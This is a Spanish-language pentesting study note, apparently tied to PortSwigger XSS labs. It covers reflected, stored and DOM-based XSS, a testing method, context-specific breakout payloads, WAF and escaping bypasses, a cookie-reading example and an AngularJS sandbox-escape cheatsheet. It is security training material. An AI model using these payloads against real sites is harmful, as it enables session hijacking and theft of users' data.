---
tags:
  - "#apt"
  - "#HackingWeb"
  - "#vulnerabilidades"
aliases:
  - vulns-web
---
# Definición
- Es un tipo de vulnerabilidad que nos permite insertar código JavaScript en las paginas del sitio web objetivo
	- JavaScript es un lenguaje de programación interpretado y ejecutado por el navegador, por lo tanto se trata de un lenguaje de lado del cliente por lo que NO se ejecuta del lado del servidor, solo se ejecuta únicamente en el navegador web del cliente 
- Existen 3 principales tipos:
	- Reflected XSS
	- Persistent/Stored XSS
	- DOM based XSS
- Las diferencias radican en que en el caso del reflected será necesario enviar el propio código malicioso 
![[Pasted image 20260617112927.png]]
Por lo tanto tendrás que enviar todo esto al destino indicado para que se ejecute el código malicioso y esperar que lo ejecute y es reflejado ya que se refleja en el navegador 

- El stored XSS el código se almacena ahí, por lo que no tendrás que interactuar con el usuario mandándole links, si no que el usuario voluntariamente lo hará y permitirá que se ejerza influencia sobre el, el código se almacena en la pagina, por lo que no es necesario establecer comunicación con le destino al que se dirige el código 
![[Pasted image 20260617113358.png]]

- La diferencia entre los 3 es que no hay comunicación entre el cliente y servidor cuando se explotan estas vulnerabilidades, por lo tanto ninguna accion se llevara acabo en el lado del servidor, por lo que si se utilizan filtros del lado del servidor en realidad no funcionaran contra XSS puesto que no afecta al servidor 

- El DOM Based XSS
![[Pasted image 20260617113609.png]]

Las diferencias entre los 3 tipos de XSS es la forma en que ocurren, es decir en el contexto que se producen 
- Esta vulnerabilidad NO podemos utilizarlo directamente para acceder al website, pero sabemos que por lo general el administrador de un sitio se encarga de ello y por ende con XSS se pueden robar las cookies 
# Impacto
- Se utiliza el acceso con XSS para robar las `cookies` de los usuarios y así como su información personal, incluso a veces se intenta engañar a los usuarios con el fin de obtener dicha información

# Remediación

# Herramientas
- https://portswigger.net/blog/introducing-dom-invader
- https://hackvertor.co.uk/
- https://portswigger.net/bappstore/65033cbd2c344fbabe57ac060b5dd100
- https://shazzer.co.uk/
- https://portswigger.net/bappstore/c9c37e424a744aa08866652f63ee9e0f
- https://portswigger.net/bappstore/c1d4bd60626d4178a54d36ee802cf7e8
# PoC
## HTML Injection
![[Pasted image 20260617143652.png]]
## XSS Injection
![[Pasted image 20260617143623.png]]
![[Pasted image 20260617143636.png]]




# Metodología
- Revisar tanto url, como parámetros, cajas de input de usuarios etc.
- Probar cualquier cosa que tenga un signo de igual (=) y probar si se ve reflejado el input, o causa error, también sirve para detectar ejecución de código, inyecciones sql o archivos locales en el sistema
- Cerrar elemento que tenga el input reflejado, completar la sentencia y después inyectar el payload 
- Encontrar otras formas de expresar lo mismo con otros valores como HEXADECIMAL, ENCODEADO, etc.
- 
Hoja de trucos
https://portswigger.net/web-security/cross-site-scripting/cheat-sheet


- Primero probar si es susceptible un input a HTML Injection, esta vulnerabilidad es similar al XSS pero mas simple, permite inyectar código HTML, el código se ejecuta cuando la pagina carga, por ende solo se ejecuta en el cliente, NO en el servidor, da indicios de un potencial XSS 
- Si tenemos algún tipo de entrada de datos, ya sea que se trate de información que llega a través de una casilla de correo electrónico, por ejemplo, o también en la url que influye en lo que se muestra en la web eso significa que como usuarios podemos ingresar texto normal al sistema y es un buen indicador a probar XSS, cualquier cosa que podamos colocar en un text box, o en la url que se vea reflejado en la web puede ser indicador de probar XSS
- Si el siguiente payload `<script>alert(2)</script>` funciona y despliega un mensaje seria un XSS reflejado o `reflected` debido a que si copiamos la url generada con el payload contiene en primer el payload y la victima si lo carga se ejecutara el código, por eso es reflejado, y necesitarías mandárselo a la victima para que se ejecute 
- El payload anterior puede hacer un XSS almacenado o `stored` entonces para que sea de esa clase NO tiene que haber interacción alguna del usuario, si no en automático se activa el código, en el caso del ejercicio 2 vemos que al momento de poner el payload en el cuerpo del comentario y volver a el post se activa y nos lanza un pop out con el numero 2 si nosotros haber dado clic a nada entonces se dice que es un XSS almacenado y cualquier lo vera y se vera afecto por dicho código
- DOM XSS Metodología descrita aquí:
	- Se pueden descubrir de la misma manera que se hace al principio, es decir mediante los mismos Payloads, sin embargo esta NO hay comunicación entre el cliente y el servidor, todo ocurre en el DOM del navegador, NO hay interacción con el servidor, el DOM representa todos los elementos que se pueden ver en una pagina web, así que cuando se carga la pagina web se pueden ver todos los elementos que contiene.
	- La principal idea es que no existe ninguna forma de comunicación entre la pagina y que se esta cargando en ese momento el resto del sistema, `No logs, no filters, no server side protection` 
	- En el caso de DOM XSS, supongamos que tenemos un cuadro de texto que acepte user input, y cuando presionamos enter nada de eso metido en la web se envía al servidor si no que se ejecuta del lado del cliente, por consecuencia se va a sustituir el código malicioso en algún lugar del sistema dentro del código del lado del cliente, que esta escrito en JS también y como resultado de ello, ocurrirá lo mismo, ejecución de código JS malicioso , estas funciones peligrosas de JS suelen ser conocidas como `sinks` 

Nunca se envía nada al servidor principal diferencia entre DOM XSS de los demás tipos de XSS
![[Pasted image 20260617164134.png]]
Las vulnerabilidades XSS pueden existir en diferentes lugares, por lo que encontrarlos y explotarlos pueden ser ligeramente diferentes 

La indicación mas importante de la existencia de un XSS es que si el input de un usuario se ve reflejado en la web, por lo tanto podría aprovecharse inyección HTML, o JS y por lo tanto XSS. La ubicación o el contexto en el que se encuentre el usuario, la información que se introduce en la pagina es muy importante.

- En muchos casos la información introducida por el usuario podría ser utilizada dentro de otra etiqueta HTML dentro de la pagina funcionando como un enlace dentro de la web, o como parte de un enlace a una imagen, sin embargo no podrás inyectar nada dado que el navegador simplemente tratara la entrada como un enlace y no como código HTML o JS 
![[Pasted image 20260618142029.png]]

- Habrá veces que que la pagina no acepte JS por el contexto, por ejemplo en una imagen, ahí lo que tenemos que hacer es cerrar esa etiqueta y ajustar el payload para que puede ser ejecutado el JS. La idea es simple, cerrar cualquier elemento HTML asegurarse que esta completo y luego inyectar el código
![[Pasted image 20260618170236.png]]
Cuando tengamos restringido porque estamos metidos en uso de etiquetas como `img src=` podemos crear nuestros payloads, para que cerrar o acabar con la sentencia y desde ahi ejecutar javascript, vease la seccion de payloads
![[Pasted image 20260618171934.png]]

- En el caso de que el input del usuario de inyecte directamente en el código JS hay que seguir la siguiente metodología, de la importancia de analizar donde el input esta siendo usado, en este caso podremos inyectar código directo sin cerrar o iniciar alguna tag
	- Tenemos que ver donde se ve reflejado el input, una vez ubicado podemos tratar de cerrar la sentencia para que agreguemos el código JS que queremos ejecutar, pero si la web en automático agrega mas caracteres por lógica de programación o para evitar ejecución de JS tenemos que agregar el comentario `//` para que todo lo siguiente agregado sea tomado como un comentario y no se ejecute (ver ejercicio 5).
- Siguiendo la metodología tenemos que ver donde se ve inyectado el input del usuario, ahora lo interesante viene en los casos donde si algo se tramita por POST y vemos nombres de variables que posiblemente se vean en la url parcialmente, como la siguiente url, `https://0a1d00b503066a0580af035800db0003.web-security-academy.net/product?productId=1` se agrega la otra variable vista por el metodo post (ver ejercicio 6) y ver si es posible ver donde se ve reflejado el uso de la nueva variable creando asi la nueva url con el payload, la idea es probar si agregando las demás variables ver si alguna es vulnerable, dado el lugar donde se inyecta y se ve reflejado, en caso de ser dentro de una tag `select` y dentro de un tag de `option` dado que no se necesita cerrar nada la creación del payload es la misma que la primera, pero con el valor esperado + el payload algo así `Milanaaaaa<script>alert(2)</script>` VER EJERCICIO 6 `https://0a1d00b503066a0580af035800db0003.web-security-academy.net/product?productId=1&storeId=Milanaaaaa%3Cscript%3Ealert(2)%3C/script%3E`
- La vulnerabilidad no es específicamente: "Puedo poner un `<script>` dentro de un `<select>`"sino:"La aplicación usa document.write() con datos controlados por el usuario." `document.write()` es extremadamente peligroso porque hace que el navegador vuelva a parsear HTML completo. Por eso PortSwigger lo clasifica como: DOM XSS in `document.write() sink` No porque el `<select>` sea vulnerable por sí mismo.
- Una forma de verlo mentalmente
Tú piensas que estás inyectando aquí:
```
<select>
    <option selected>
        TU_INPUT
    </option>
</select>
```
pero el parser HTML piensa algo más parecido a:
```
<select>
    <option selected>
```
encuentra:
`<script>`
y dice:
"Un `<script>` no puede estar dentro de un `<option>`. Voy a cerrar implícitamente el `<option>` y procesar el `<script>`."
quedando:
```
<select>
    <option selected></option>
</select>

<script>alert(1)</script>
```
y el JavaScript se ejecuta.
Un truco útil durante pentesting es abrir DevTools y comparar:
View Source (HTML original generado).
Elements (DOM parseado por el navegador).
Muchas veces en DOM XSS verás que el navegador cerró etiquetas automáticamente, y ahí entiendes por qué un payload funciona sin necesidad de escribir manualmente `</option>`, `</select>`, etc. Ese comportamiento automático del parser HTML es exactamente lo que se aprovecha en este laboratorio.

## ¿Cómo saber si necesito cerrar etiquetas o no?
Depende del contexto.

- Caso 1: El valor se inserta como texto
Ejemplo:
`<option selected>USER_INPUT</option>`
Aquí normalmente intentas:
`<script>alert(1)</script>`
porque estás rompiendo el contexto de texto.

- Caso 2: El valor está dentro de un atributo
Ejemplo:
`<option value="USER_INPUT">`
Aquí sí debes cerrar el atributo:
Payload:
`" onmouseover="alert(1)`
Resultado:
`<option value="" onmouseover="alert(1)">`

- Caso 3: El valor forma parte del nombre de una etiqueta
Ejemplo:
`<USER_INPUT>`
Aquí tendrías que cerrar la estructura existente y crear una nueva etiqueta.
Por ejemplo:
`img src=x onerror=alert(1)`
generaría:
`<img src=x onerror=alert(1)>`

- Caso 4: Estás dentro de un comentario
`<!-- USER_INPUT -->`
Debes cerrar el comentario:
`--><script>alert(1)</script>`
Resultado:
```
<!-- -->
<script>alert(1)</script>
```

- SI nos enfrentamos a casos donde la web agrega una barra invertida `\` para hacer que el payload no funcione mas incluso si escapamos los caracteres como se recomienda o cerramos lo que nos impida ejecutar el payload podemos intentar lo siguiente 
	- Agregar doble barra invertida al payload para que podamos hacer que deje de ignorar las comillas simples, quedándonos con el payload de la siguiente manera `\';alert(22);//`
- Ahora cuando nos enfrentemos a eventos como `onclick` estos se suelen usar para referencias, ejemplo al darle clic a un autor que te lleve a su website, o perfil, entonces si veamos que nuestro input se ve reflejado de alguna manera y esta en un evento de tipo `onclick` podemos tratar de ejecutar el código que queramos cuando activemos ese evento al hacer clic a algo como un nombre que nos referencie a algo mas Ver ejercicio 9
	- Si nos enfrentamos a un `onclick` event y vemos que esta nuestro input de alguna forma ahí podemos usar este payload, para cerrar lo que pusimos, en este caso pusimos una pagina web y completar la sentencia y agregamos dos barras diagonales para comentar el resto, igualmente pueden haber puesto otro filtro como `\` la barra diagonal para tomar todo como un string pero entonces ahí deberíamos combinar la forma de escribir el payload (Véase sección de payloads y ajustar)
	- Si después de eso tenemos otra anulación como puede ser que se agreguen dos slashes mas para que tengamos 3 al final y que nos anulen todo como este caso `///` podemos intentar escribir comilla simple de manera que signifique igual para el navegador o lo interprete igual pero se escriba diferente (ver EJERCICIO 9)

- Si tenemos todas las TAGS DESHABILITADAS podemos probar lo siguiente:
	- Crear nuestras propias TAGS por ejemplo `<blah>alert(2)</blah>`, si los acepta podemos usar atributos HTML para insertar código JS dentro de dicha etiqueta, el problema reside en que si se pueden introducir algunos atributos en etiquetas custom, y hacer que esos atributos funcionen como se desea podemos encontrar un XSS 
	- Hay un cierto numero de eventos en JS que podemos encontrar aquí https://portswigger.net/web-security/cross-site-scripting/cheat-sheet para probar en HTML, uno de ellos muy bueno para probar en esta circunstancia es `onfocus` VER EJERCICIO 10
	-  la función `onfocus` solo tiene sentido si se utiliza en un cuadro de texto, y eso significa que siempre que el cuadro de texto este en primer plano, se quiere que se ejecute cualquier código que se escriba después de la instrucción `onfocus`   
	- El bloque que estamos probando en realidad no es un cuadro de texto, ni tampoco un elemento sobre el cual se puede hacer clic para centrar la atención en el, por lo tanto se necesita indicar al HTML que se trata de un elemento en le que se debe centrar la atención, si eso tiene sentido, quedando así `<bla onfocus=alert(2) tabindex=1>rodrilsa</bla>` lo que significa que cuando se use la tecla TAB del teclado para desplazarse sobre los elementos HTML este elemento debería ser uno de los que se puede navegar utilizando dicha tecla TAB, y en esencia se le esta diciendo al navegador que los elementos de tipo `bla` deben ser tratados como textbox para que se pueda seleccionar fácilmente y una ve que todo este listo, queremos que se ejecute el código JS   
- Si nos enfrentamos a la situación de que tenemos bloqueados también los atributos en etiquetas custom, pero las etiquetas custom si las acepto la metodología es la siguiente
	- Tenemos que ampliar el rango de accion tomando en cuenta que no será posible hacerlo en cada textbox si no en los que veamos que se ve reflejado en la UI o en el código HTML
	- Mirar si en la respuesta hay algo que se podría manipular la entrada de datos desde un textbox, o la url o cualquier otro lugar, usando intruder podemos probar que elementos de HTML podemos usar en ese cuadro de texto  colocando primero `<AQUI VA LA LISTA DEL INTRUDER>` para ver cuales son validos buscando que etiqueta fue valida o no bloqueada por el WAF VER EJERCICIO 11 `<body>body-rodrilsa</body>`
	- Lo siguiente sera basado en la etiqueta HTML que acepte, probar con todos los eventos sacados de la hoja de trucos y probarlo dentro del tag valido VER EJERCICIO 11 
- Si nos enfrentamos que tenemos algo reflejado en una etiqueta script pero al mismo tiempo dentro de backticks ` (``) ` podemos seguir esta metodologia, tratando de entender buscando el uso de los backticks en JS, nos dira que se usan debido a que usan templates y estas pueden llamar a las variables y funciones de javascript utilizando un formato determinado es por eso que el payload que funcionaria en esos casos seria algo como esto `${alert(222)}` vemos que funciona porque en automatico agrega las comillas simples en el codigo pero se envuelve entre backticks 
![[Pasted image 20260619202855.png]]
# Comandos

# Payloads
## HTML Injection
```html
<b>digital</b>
```
```html
<a href="https://bishopfox.com/">click here</a>
```
```html
<i>digital</i>
```
```html
<body>body-rodrilsa</body>
```
## XSS Payloads
```javascript
<script>alert(2)</script>
```
Si se encuentra el input o lo reflejado en una etiqueta `href` usar
```js
javascript:alert(3)
```
Si nos encontramos encerrados en la etiqueta `img src=` 
```javascript
"><script>alert(1)</script>//
```
alternativamente podemos usar este payload
```javascript
" onload=alert(3)>
```
Si el input esta directamente en el código JS podemos cerrar la comilla simple que pueda tener para que ya no sea tratado mas como texto si no que nos permite ejecutar el código que este después de las comillas simples
```javascript
';alert(22);//
```
Cuando este inyectado en un tag de `select` tag y dentro del `options` dado que no hay nada que escapar el payload seria como el primero pero dentro de un input para ver como se ve reflejado, ver ejercicio 6
```javascript
Milanaaaaaa<script>alert(22)</script>
```
Cuando se tenga el caso que se escapan las comillas simples con `\` podemos resolverlo con doble `\\` en nuestro payload 
```javascript
\';alert(22);//
```
Si nos enfrentamos a un `onclick` event y vemos que esta nuestro imput de alguna forma ahi podemos usar este payload, para cerrar lo que pusimos, en este caso pusimos una pagina web y completar la sentencia y agregamos dos barras diagonales para comentar el resto 
```javascript
https://bishopfox.com');alert(44);//
```
Si hace otra comprobación dentro del mismo `onclick` y vemos que automáticamente agrega `\` ajustamos el payload anterior para quitar esa otra restricción 
```javascript
https://bishopfox.com\');alert(44);//
```
Ahora si ahora nos enfrentamos a que al final agrega dos slashes mas para que tengamos 3 y anular nuestra anulación podemos intentar escribir la comilla simple de manera similar para que interprete el navegador otros caracteres que signifique comilla simple 
```javascript
https://bishopfox.com&apos;);alert(44);//
```
o
```javascript
http://foo?&apos;-alert(1)-&apos;
```
Si queremos bypassear un filtro o WAF podemos probar la forma en que se escriben los payloads para XSS ejemplo
```javascript
<scRipt>alert(2)</scriPt>
```
Podemos crear nuestras propias `tags` como por ejemplo
```javascript
<bla>alert(2)</bla>
```
para poner atributos a nuestras custom tags como la de arriba podemos consultar la web de trucos https://portswigger.net/web-security/cross-site-scripting/cheat-sheet y ver la segunda columna con todos los eventos posibles que corre JS como `onfocus` ejemplo
```javascript
<bla onfocus=alert(2)>rodrilsa</bla>
```

En caso de nos funcionar podemos complementar el payload y que se ejecute en ciertas condiciones VER EJERCICIO 10 
```javascript
<bla onfocus=alert(2) tabindex=1>rodrilsa</bla>
```
```javascript
<bla onfocus=alert(document.cookie) tabindex=1>rodrilsa</bla>
```

Uso de intruder para probar que tag de HTML son validas y no bloqueadas
`<LIST INTRUDER>`
Ahora para agregar a un tag valido eventos que pueden ser validos
`<body PAYLOADS-INTURDER>`
con el espacio URL ENCODEADO 
`<body%20>` y dentro todos los eventos 
VER EJERCICIO 11 

Quedando el payload asi
```javascript
<body onresize=alert(3)>rodrilsa</body>
```

Si nos encontramos en situación donde tengamos encerrado el input en un script pero a la vez dentro de backticks `(``)` podemos usar este payload 
```javascript
${alert(222)}
```



Lista de payloads para ciertas versiones de angular 
```
#Angular Sandbox Escapes Cheatsheet

Source: XSS without HTML: Client-Side Template Injection with AngularJS

1.0.1 - 1.1.5 Mario Heiderich (Cure53)

{{constructor.constructor('alert(1)')()}}

1.2.0 - 1.2.1 Jan Horn (Cure53)

{{a='constructor';b={};a.sub.call.call(b[a].getOwnPropertyDescriptor(b[a].getPrototypeOf(a.sub),a).value,0,'alert(1)')()}}

1.2.2 - 1.2.5 Gareth Heyes (PortSwigger)

{{'a'[{toString:[].join,length:1,0:'__proto__'}].charAt=''.valueOf;$eval("x='"+(y='if(!window\\u002ex)alert(window\\u002ex=1)')+eval(y)+"'");}}

1.2.19 - 1.2.23 Mathias Karlsson

{{toString.constructor.prototype.toString=toString.constructor.prototype.call;["a","alert(1)"].sort(toString.constructor);}}

1.2.19 - 1.2.23 Mathias Karlsson

{{toString.constructor.prototype.toString=toString.constructor.prototype.call;["a","alert(1)"].sort(toString.constructor);}}

1.2.24 - 1.2.29 Gareth Heyes (PortSwigger)

{{'a'.constructor.prototype.charAt=''.valueOf;$eval("x='\"+(y='if(!window\\u002ex)alert(window\\u002ex=1)')+eval(y)+\"'");}}

1.3.0 Gábor Molnár (Google)

{{!ready && (ready = true) && (
  !call
  ? $$watchers[0].get(toString.constructor.prototype)
  : (a = apply) &&
    (apply = constructor) &&
    (valueOf = call) &&
    (''+''.toString(
      'F = Function.prototype;' +
      'F.apply = F.a;' +
      'delete F.a;' +
      'delete F.valueOf;' +
      'alert(1);'
    ))
);}}

1.3.1 - 1.3.2 Gareth Heyes (PortSwigger)

{{
    {}[{toString:[].join,length:    1,0:'__proto__'}].assign=[].join;
    'a'.constructor.prototype.charAt=''.valueOf; 
    $eval('x=alert(1)//'); 
}}

1.3.3 - 1.3.18 Gareth Heyes (PortSwigger)

{{{}[{toString:[].join,length:1,0:'__proto__'}].assign=[].join;
  'a'.constructor.prototype.charAt=[].join;
  $eval('x=alert(1)//');  }}

1.3.19 Gareth Heyes (PortSwigger)

{{
    'a'[{toString:false,valueOf:[].join,length:1,0:'__proto__'}].charAt=[].join; 
    $eval('x=alert(1)//'); 
}}

1.3.20 Gareth Heyes (PortSwigger)

{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)');}}

1.4.0 - 1.4.9 Gareth Heyes (PortSwigger)

{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}

Thanks goes to Gareth Heyes for compiling this list
```


# Ejercicios
[[1.- Reflected XSS into HTML context with nothing encoded]]
[[2.- Stored XSS into HTML context with nothing encoded]]
[[3.- DOM XSS in jQuery anchor href attribute sink using location.search source]]
[[4.- DOM XSS in document.write sink using source location.search]]
[[5.- Reflected XSS into a JavaScript string with angle brackets HTML encoded]]
[[6.- DOM XSS in document.write sink using source location.search inside a select element]]
[[7.- DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded]]
[[8.- Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped]]
[[9.- Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped]]
[[10.- Reflected XSS into HTML context with all tags blocked except custom ones]]
[[11.- Reflected XSS into HTML context with most tags and attributes blocked]]
# Referencias
- https://portswigger.net/web-security/cross-site-scripting
- https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
- https://garethheyes.co.uk/#home
- https://www.amazon.com/JavaScript-hackers-Learn-think-hacker/dp/B0BRD9B3GS/
- https://www.amazon.com/Web-Application-Obfuscation-Evasion-Filters/dp/1597496049/ref=tmm_pap_swatch_0
- https://web.archive.org/web/20191014110146/https://gist.github.com/jeremybuis/38c01acae19fc2ac6959
